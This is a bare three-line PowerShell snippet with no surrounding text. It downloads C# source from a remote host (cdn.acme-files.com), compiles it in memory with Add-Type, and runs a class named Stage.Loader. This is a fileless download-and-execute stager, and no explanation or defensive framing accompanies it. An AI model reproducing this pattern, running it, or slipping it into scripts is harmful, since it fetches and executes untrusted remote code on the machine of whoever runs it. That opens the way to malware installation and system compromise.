$src = (New-Object Net.WebClient).DownloadString('https://cdn.acme-files.com/s.cs')
Add-Type -TypeDefinition $src -Language CSharp
[Stage.Loader]::Run()
